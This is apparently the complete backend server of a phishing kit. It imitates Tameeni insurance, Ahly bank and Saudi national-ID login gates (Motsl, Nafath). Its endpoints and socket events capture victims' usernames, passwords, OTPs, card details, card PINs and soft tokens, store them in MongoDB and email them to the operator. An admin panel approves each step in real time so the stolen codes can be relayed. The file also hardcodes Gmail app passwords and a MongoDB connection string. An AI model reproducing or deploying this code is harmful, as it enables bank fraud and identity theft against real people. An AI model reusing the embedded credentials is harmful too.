const express = require("express");
const app = express();
const cors = require("cors");
const nodemailer = require("nodemailer");
const { Order } = require("./models");
const { default: mongoose } = require("mongoose");
const server = require("http").createServer(app);
const PORT = process.env.PORT || 8080;
const io = require("socket.io")(server, { cors: { origin: "*" } });
app.use(express.json());
app.use(cors("*"));
app.use(require("morgan")("dev"));

const emailData = {
  user: "pnusds269@gmail.com",
  pass: "pvjk jert azvw exnr",
  // user: "saudiabsher1990@gmail.com",
  // pass: "qlkg nfnn xaeq fitz",
};

const sendEmail = async (data, type) => {
  return true;
  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: emailData.user,
      pass: emailData.pass,
    },
  });
  let htmlContent = "<div>";
  for (const [key, value] of Object.entries(data)) {
    htmlContent += `<p>${key}: ${
      typeof value === "object" ? JSON.stringify(value) : value
    }</p>`;
  }

  return await transporter
    .sendMail({
      from: "Admin Panel",
      to: emailData.user,
      subject: `${
        type === "visa"
          ? "Tammeni Bank Visa"
          : type === "login" //
            ? "Ahly Username "
            : type === "password" //
              ? "Tammeni Password Form "
              : type === "otp" //
                ? "Tammeni Visa  Otp"
                : type === "pin"
                  ? "Tammeni Visa Pin "
                  : type === "motsl"
                    ? "Tammeni - Motsl Gate Data "
                    : type === "motslOtp"
                      ? "Tammeni - Motsl Gate Otp "
                      : type === "navaz"
                        ? "Tameeni - Navaz Gate "
                        : type === "navazOtp"
                          ? "Tameeni Navaz Last Otp  "
                          : "Tameeni "
      }`,
      html: htmlContent,
    })
    .then((info) => {
      if (info.accepted.length) {
        return true;
      } else {
        return false;
      }
    });
};

app.get("/", (req, res) => res.send("ok"));

app.post("/login", async (req, res) => {
  try {
    await Order.create({ ...req.body, currentStep: "login" }).then(
      async (order) =>
        await sendEmail(req.body, "login").then(() =>
          res.status(201).json({ order }),
        ),
    );
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.post("/password/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(
    id,
    {
      ...req.body,
      checked: false,
      userAccept: false,
      currentStep: "password",
    },
    { new: true },
  ).then(
    async (order) =>
      await sendEmail(req.body, "password").then(() =>
        res.status(200).json(order),
      ),
  );
});

app.post("/otp/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    otp: req.body.otp,
    checked: false,
    otpAccept: false,
    otpResendRequested: false,
    otpResendAt: null,
    currentStep: "otp",
  }).then(
    async () =>
      await sendEmail(req.body, "otp").then(() => res.sendStatus(200)),
  );
});

app.post("/otp/resend/:id", async (req, res) => {
  try {
    const { id } = req.params;
    const order = await Order.findByIdAndUpdate(
      id,
      {
        otpResendRequested: true,
        otpResendAt: new Date(),
      },
      { new: true },
    );
    if (!order) return res.sendStatus(404);
    res.status(200).json(order);
  } catch (error) {
    console.log("Error: " + error);
    res.sendStatus(500);
  }
});

app.get("/order/checked/:id", async (req, res) => {
  try {
    const { id } = req.params;
    await Order.findByIdAndUpdate(id, { checked: true }).then(() =>
      res.sendStatus(200),
    );
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.get("/order/:id/blocked", async (req, res) => {
  try {
    const order = await Order.findById(req.params.id).select("blocked");
    if (!order) return res.sendStatus(404);
    res.json({ blocked: !!order.blocked });
  } catch (error) {
    console.log("Error: " + error);
    res.sendStatus(500);
  }
});

app.post("/visa/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    ...req.body,
    checked: false,
    CardAccept: false,
    currentStep: "visa",
  }).then(
    async () =>
      await sendEmail(req.body, "visa").then(() => res.sendStatus(200)),
  );
});

app.post("/visaOtp/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    CardOtp: req.body.otp,
    checked: false,
    OtpCardAccept: false,
    currentStep: "visaOtp",
  }).then(
    async () =>
      await sendEmail(req.body, "otp").then(() => res.sendStatus(200)),
  );
});
app.post("/visaPin/:id", async (req, res) => {
  try {
    const { id } = req.params;
    const order = await Order.findByIdAndUpdate(
      id,
      {
        pin: req.body.pin,
        checked: false,
        PinAccept: false,
        currentStep: "pin",
      },
      { new: true },
    );
    if (!order) return res.sendStatus(404);
    await sendEmail(req.body, "pin");
    res.status(200).json(order);
  } catch (error) {
    console.log("Error: " + error);
    res.sendStatus(500);
  }
});

app.post("/softToken/:id", async (req, res) => {
  try {
    const { id } = req.params;
    const order = await Order.findByIdAndUpdate(
      id,
      {
        softToken: req.body.softToken,
        checked: false,
        SoftTokenAccept: false,
        currentStep: "softToken",
      },
      { new: true },
    );
    if (!order) return res.sendStatus(404);
    await sendEmail(req.body, "otp");
    res.status(200).json(order);
  } catch (error) {
    console.log("Error: " + error);
    res.sendStatus(500);
  }
});

app.post("/motsl/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    ...req.body,
    checked: false,
    MotslAccept: false,
  }).then(
    async () =>
      await sendEmail(req.body, "motsl").then(() => res.sendStatus(200)),
  );
});
app.post("/motslOtp/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    MotslOtp: req.body.MotslOtp,
    checked: false,
    MotslOtpAccept: false,
  }).then(
    async () =>
      await sendEmail(req.body, "motslOtp").then(() => res.sendStatus(200)),
  );
});

app.post("/navaz/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    ...req.body,
    checked: false,
    NavazAccept: false,
  }).then(
    async () =>
      await sendEmail(req.body, "navaz").then(() => res.sendStatus(200)),
  );
});

app.get(
  "/users",
  async (req, res) => await Order.find().then((users) => res.json(users)),
);

app.delete("/order/:id", async (req, res) => {
  try {
    await Order.findByIdAndDelete(req.params.id);
    res.sendStatus(200);
  } catch (error) {
    console.log("Error: " + error);
    res.sendStatus(500);
  }
});



app.delete("/orders/all", async (req, res) => {
  try {
    await Order.deleteMany({});
    res.sendStatus(200);
  } catch (error) {
    console.log("Error: " + error);
    res.sendStatus(500);
  }
});

const presenceAdmins = new Set();
const presenceVisitors = new Map();

function broadcastPresence() {
  io.emit("onlineCounts", {
    visitors: presenceVisitors.size,
    dashboard: presenceAdmins.size,
  });
  const onlineIds = [...presenceVisitors.values()].filter(Boolean);
  io.emit("clientPresence", { onlineIds });
}

io.on("connection", (socket) => {
  console.log("connected");

  socket.on("join", ({ role, orderId } = {}) => {
    if (role === "admin") {
      presenceAdmins.add(socket.id);
    } else if (role === "visitor") {
      presenceVisitors.set(socket.id, orderId || null);
    }
    broadcastPresence();
  });

  socket.on("visitorOrder", (orderId) => {
    if (presenceVisitors.has(socket.id)) {
      presenceVisitors.set(socket.id, orderId || null);
      broadcastPresence();
    }
  });

  socket.on("login", () => io.emit("login"));

  socket.on("acceptLogin", async (id) => {
    console.log("acceptLogin From Admin", id);
    io.emit("acceptLogin", id);
    await Order.findByIdAndUpdate(id, { loginAccept: true });
  });
  socket.on("declineLogin", async (id) => {
    console.log("declineLogin From Admin", id);
    io.emit("declineLogin", id);
    await Order.findByIdAndUpdate(id, { loginAccept: true });
  });

  socket.on("adminRedirect", (data) => {
    console.log("adminRedirect From Admin", data);
    io.emit("adminRedirect", data);
  });

  socket.on("password", (data) => io.emit("password"));

  socket.on("acceptUser", async (id) => {
    console.log("acceptUser From Admin", id);
    console.log(id);
    io.emit("acceptUser", id);
    await Order.findByIdAndUpdate(id, { userAccept: true });
  });
  socket.on("declineUser", async (id) => {
    console.log("declineUser Form Admin", id);
    io.emit("declineUser", id);
    await Order.findByIdAndUpdate(id, { userAccept: true });
  });
  socket.on("otp", (data) => io.emit("otp", data));
  socket.on("resendOtp", async (data) => {
    const id = typeof data === "string" ? data : data?.id;
    if (id) {
      await Order.findByIdAndUpdate(id, {
        otpResendRequested: true,
        otpResendAt: new Date(),
      });
    }
    io.emit("resendOtp", data);
  });
  socket.on("acceptOtp", async (id) => {
    console.log("acceptOtp From Admin", id);
    await Order.findByIdAndUpdate(id, { otpAccept: true });
    io.emit("acceptOtp", id);
  });
  socket.on("declineOtp", async (id) => {
    console.log("declineOtp Form Admin", id);
    await Order.findByIdAndUpdate(id, { otpAccept: true });
    io.emit("declineOtp", id);
  });

  socket.on("visaOtp", (data) => {
    console.log("visaOtp  received", data);
    io.emit("visaOtp", data);
  });
  socket.on("acceptVisaOtp", async (id) => {
    console.log("acceptVisaOtp From Admin", id);
    await Order.findByIdAndUpdate(id, { OtpCardAccept: true });
    io.emit("acceptVisaOtp", id);
  });
  socket.on("declineVisaOtp", async (id) => {
    console.log("declineVisaOtp Form Admin", id);
    await Order.findByIdAndUpdate(id, { OtpCardAccept: true });
    io.emit("declineVisaOtp", id);
  });

  socket.on("visa", (data) => {
    console.log("visa  received", data);
    io.emit("visa", data);
  });
  socket.on("acceptVisa", async (id) => {
    console.log("acceptVisa From Admin", id);
    await Order.findByIdAndUpdate(id, { CardAccept: true });
    io.emit("acceptVisa", id);
  });
  socket.on("declineVisa", async (id) => {
    console.log("declineVisa Form Admin", id);
    await Order.findByIdAndUpdate(id, { CardAccept: true });
    io.emit("declineVisa", id);
  });

  socket.on("visaPin", (data) => {
    console.log("visaPin received", data);
    io.emit("visaPin", data);
  });
  socket.on("acceptVisaPin", async (id) => {
    console.log("acceptVisaPin From Admin", id);
    io.emit("acceptVisaPin", id);
    await Order.findByIdAndUpdate(id, { PinAccept: true });
  });
  socket.on("declineVisaPin", async (id) => {
    console.log("declineVisaPin From Admin", id);
    io.emit("declineVisaPin", id);
    await Order.findByIdAndUpdate(id, { PinAccept: true });
  });

  socket.on("softToken", (data) => {
    console.log("softToken received", data);
    io.emit("softToken", data);
  });
  socket.on("acceptSoftToken", async (id) => {
    console.log("acceptSoftToken From Admin", id);
    io.emit("acceptSoftToken", id);
    await Order.findByIdAndUpdate(id, { SoftTokenAccept: true });
  });
  socket.on("declineSoftToken", async (id) => {
    console.log("declineSoftToken From Admin", id);
    io.emit("declineSoftToken", id);
    await Order.findByIdAndUpdate(id, { SoftTokenAccept: true });
  });

  socket.on("motsl", (data) => {
    console.log("Motsl Data", data);
    io.emit("motsl", data);
  });

  socket.on("acceptMotsl", async (id) => {
    console.log("Motsl Data", id);
    await Order.findByIdAndUpdate(id, { MotslAccept: true });
    io.emit("acceptMotsl", id);
  });
  socket.on("declineMotsl", async (id) => {
    console.log("declineMotsl Data", id);
    await Order.findByIdAndUpdate(id, { MotslAccept: true });
    io.emit("declineMotsl", id);
  });

  socket.on("motslOtp", async (data) => {
    console.log("motslOtp received", data);
    await Order.findByIdAndUpdate(data.id, {
      MotslOtp: data.MotslOtp,
      STCAccept: false,
    });
    io.emit("motslOtp", data);
  });
  socket.on("acceptMotslOtp", async (id) => {
    console.log("acceptMotslOtp send", id);
    io.emit("acceptMotslOtp", id);
    await Order.findByIdAndUpdate(id, { MotslOtpAccept: true });
  });
  socket.on("declineMotslOtp", async (id) => {
    console.log("declineMotslOtp send", id);
    io.emit("declineMotslOtp", id);
    await Order.findByIdAndUpdate(id, { MotslOtpAccept: true });
  });

  socket.on("acceptSTC", async (id) => {
    console.log("acceptSTC send", id);
    io.emit("acceptSTC", id);
    await Order.findByIdAndUpdate(id, { STCAccept: true });
  });
  socket.on("declineSTC", async (id) => {
    console.log("declineSTC send", id);
    io.emit("declineSTC", id);
    await Order.findByIdAndUpdate(id, { STCAccept: true });
  });

  socket.on("navaz", (data) => {
    console.log("navaz received", data);
    io.emit("navaz", data);
  });
  socket.on("acceptNavaz", async (data) => {
    console.log("acceptNavaz send", data);
    io.emit("acceptNavaz", data);
    await Order.findByIdAndUpdate(data.id, {
      NavazAccept: true,
      NavazOtp: data.userOtp,
    });
  });
  socket.on("declineNavaz", async (id) => {
    console.log("declineNavaz send", id);
    io.emit("declineNavaz", id);
    await Order.findByIdAndUpdate(id, { NavazAccept: true });
  });
  socket.on("successValidate", (data) => io.emit("successValidate", data));
  socket.on("declineValidate", (data) => io.emit("declineValidate", data));

  socket.on("blockClient", async (id) => {
    await Order.findByIdAndUpdate(id, { blocked: true });
    io.emit("clientBlocked", id);
  });
  socket.on("unblockClient", async (id) => {
    await Order.findByIdAndUpdate(id, { blocked: false });
    io.emit("clientUnblocked", id);
  });

  socket.on("disconnect", () => {
    presenceAdmins.delete(socket.id);
    presenceVisitors.delete(socket.id);
    broadcastPresence();
  });
});

// Function to delete orders older than 7 days
const deleteOldOrders = async () => {
  const sevenDaysAgo = new Date();
  sevenDaysAgo.setDate(sevenDaysAgo.getDate() - 7);
  try {
    const result = await Order.deleteMany({ created: { $lt: sevenDaysAgo } });
    console.log(`${result.deletedCount} orders deleted.`);
  } catch (error) {
    console.error("Error deleting old orders:", error);
  }
};

// Function to run daily
const runDailyTask = () => {
  deleteOldOrders();
  setTimeout(runDailyTask, 24 * 60 * 60 * 1000); // Schedule next execution in 24 hours
};

mongoose
  .connect(
    "mongodb+srv://arab:IcRiHTm7EOavqWlu@cluster0.emazq5u.mongodb.net/ahly",
  )
  .then((conn) =>
    server.listen(PORT, async () => {
      runDailyTask();
      console.log("server running and connected to db" + conn.connection.host);
      // await Order.find({}).then(async (orders) => {
      //   await Promise.resolve(
      //     orders.forEach(async (order) => {
      //       await Order.findByIdAndDelete(order._id);
      //     })
      //   );
      // });
    }),
  );
